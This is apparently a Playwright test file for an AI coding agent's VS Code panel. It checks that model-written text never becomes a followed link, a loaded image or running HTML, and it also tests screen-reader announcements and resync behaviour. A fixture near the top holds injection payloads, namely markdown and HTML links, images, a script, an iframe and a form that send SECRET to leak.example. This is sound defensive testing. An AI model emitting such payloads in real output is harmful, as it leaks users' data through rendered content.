// The page itself (PLAN §3.5, §4.13): it is not trusted with anything that matters, follows nothing by itself, asks
// for nothing but its own files; it announces what a screen reader needs once, and nothing moves.
import { expect, test } from '@playwright/test'
import type { PanelState } from '../../src/shared/model.ts'
import { answer, approval, base, conversation, finishedTurn, fixture, FIXTURES } from './fixtures.ts'
import { openPanel } from './harness.ts'
import { DARK } from './themes.ts'

test.use({ viewport: { width: 320, height: 900 } })

const HOSTILE = [
  '[a link](https://leak.example/?d=SECRET) and [a file](src/net/retry.ts#L40) and [js](javascript:alert(1))',
  '![a picture](https://leak.example/p.png?d=SECRET)',
  '<a href="https://leak.example/">raw</a> <img src="https://leak.example/i.png"> <script>window.__pwned = 1</script>',
  '<iframe src="https://leak.example/"></iframe> <form action="https://leak.example/"><button>Go</button></form>',
].join('\n\n')

test('what the model writes is never an address the page follows, a picture it loads, or HTML it runs', async ({ page }) => {
  const panel = await openPanel(page, DARK)
  await panel.state(base({ conversation: conversation([...finishedTurn(), answer(HOSTILE)]) }))
  await expect(page.locator('.answer').last()).toContainText('a link')
  expect(await page.locator('body [href], body a, body img, body iframe, body form, body script:not([nonce])').count()).toBe(0)
  expect(await page.evaluate(() => (window as unknown as { __pwned?: number }).__pwned)).toBeUndefined()
  // A web link only asks the host, which shows the whole address in VS Code's own dialog first.
  await page.getByRole('link', { name: 'a link' }).click()
  await page.getByRole('link', { name: 'a file' }).click()
  expect(await panel.intents()).toEqual([
    { type: 'openLink', href: 'https://leak.example/?d=SECRET' },
    { type: 'openFile', path: 'src/net/retry.ts', line: 40 },
  ])
  expect(panel.refused).toEqual([])
  expect(await panel.violations()).toEqual([])
})

test('no state of any fixture draws an address, a picture or a frame', async ({ page }) => {
  const panel = await openPanel(page, DARK)
  for (const each of FIXTURES) {
    await panel.state(each.state)
    expect(await page.locator('body [href], body [src]:not(script), body img, body iframe, body form').count(), each.name).toBe(0)
  }
  expect(panel.refused).toEqual([])
})

test('the status line is announced once when its phase begins, not as its clock and numbers move', async ({ page }) => {
  const panel = await openPanel(page, DARK)
  const reading = fixture('reading')
  await panel.state(reading)
  const region = page.locator('[role="status"][aria-live="polite"]')
  await expect(region).toHaveText(reading.status?.text ?? '')
  // The numbers move: the region keeps what it said.
  await panel.patch([{ op: 'set', key: 'status', value: { ...(reading.status as NonNullable<PanelState['status']>), text: 'Reading the prompt: about 15,000 of 20,100 tokens · about 26 s left', progress: { done: 15_000, total: 20_100 } } }])
  await expect(page.locator('.status')).toContainText('15,000')
  await expect(region).toHaveText(reading.status?.text ?? '')
  // A new phase is said.
  await panel.patch([{ op: 'set', key: 'status', value: { phase: 'thinking', text: 'Thinking', since: undefined, progress: undefined, note: undefined, tone: 'info', actions: [] } }])
  await expect(region).toHaveText('Thinking')
  // The visible line is not itself a live region: its clock would be read every second.
  expect(await page.locator('.status[aria-live], .status [aria-live]').count()).toBe(0)
})

test('an approval that arrives is announced at once; finished sentences of the answer are announced, not every token', async ({ page }) => {
  const panel = await openPanel(page, DARK)
  const items = finishedTurn()
  await panel.state(base({ conversation: conversation(items, { running: true }) }))
  const polite = page.locator('[aria-live="polite"]:not([role])')
  const assertive = page.locator('[aria-live="assertive"]')
  // What was there when the page drew it is not read out again.
  await expect(polite).toHaveText('')
  const writing = answer('The timer is cleared in finally', { streaming: true })
  await panel.patch([{ op: 'upsert', item: writing, index: items.length }])
  await panel.patch([{ op: 'append', id: writing.id, text: ' now. The version 3.5 test' }])
  await expect(polite).toHaveText('The timer is cleared in finally now.')
  await panel.patch([{ op: 'append', id: writing.id, text: ' passes too' }])
  await expect(polite).toHaveText('The timer is cleared in finally now.')
  await panel.patch([{ op: 'upsert', item: { ...writing, text: 'The timer is cleared in finally now. The version 3.5 test passes too', streaming: false }, index: items.length }])
  await expect(polite).toHaveText('The version 3.5 test passes too')
  const card = approval()
  await panel.patch([{ op: 'upsert', item: card, index: items.length + 1 }])
  await expect(assertive).toHaveText('The agent wants to run a command outside the sandbox. The card is in the conversation; nothing runs until you answer.')
  // It is brought into view from its top, and the focus stays where it was.
  await expect(page.locator('.approval .approval-heading')).toBeInViewport()
})

test('a patch that does not follow the last is not applied: the page asks for the whole state again', async ({ page }) => {
  const panel = await openPanel(page, DARK)
  await panel.state(fixture('done'))
  await panel.raw({ type: 'patch', seq: 99, patches: [{ op: 'set', key: 'notices', value: [{ id: 'n', tone: 'info', text: 'Should not show', actions: [] }] }] })
  expect((await panel.posted()).at(-1)).toEqual({ type: 'resync' })
  await expect(page.getByText('Should not show')).toHaveCount(0)
})

test('the folder chosen after the page opened reaches it', async ({ page }) => {
  const panel = await openPanel(page, DARK)
  await panel.state(fixture('done'))
  await panel.patch([{ op: 'set', key: 'folder', value: { path: '/home/you/other', name: 'other', several: true } }])
  await expect(page.locator('.folder-line')).toContainText('Folder: other')
})

test('nothing moves: no animation runs, with reduced motion asked for or not', async ({ page }) => {
  for (const reducedMotion of [true, false]) {
    const panel = await openPanel(page, DARK, { reducedMotion })
    for (const name of ['thinking', 'reading', 'running-tool']) {
      await panel.state(fixture(name))
      expect(await page.evaluate(() => document.getAnimations().length), name).toBe(0)
      // The bar is a determinate one: never the pulsing kind.
      expect(await page.locator('progress').count()).toBe(0)
    }
  }
})

test('until the host speaks, the page says it is starting, and asks for the state', async ({ page }) => {
  const panel = await openPanel(page, DARK)
  await expect(page.getByRole('status')).toHaveText('Fieldbook is starting…')
  expect(await panel.posted()).toEqual([{ type: 'ready' }])
})
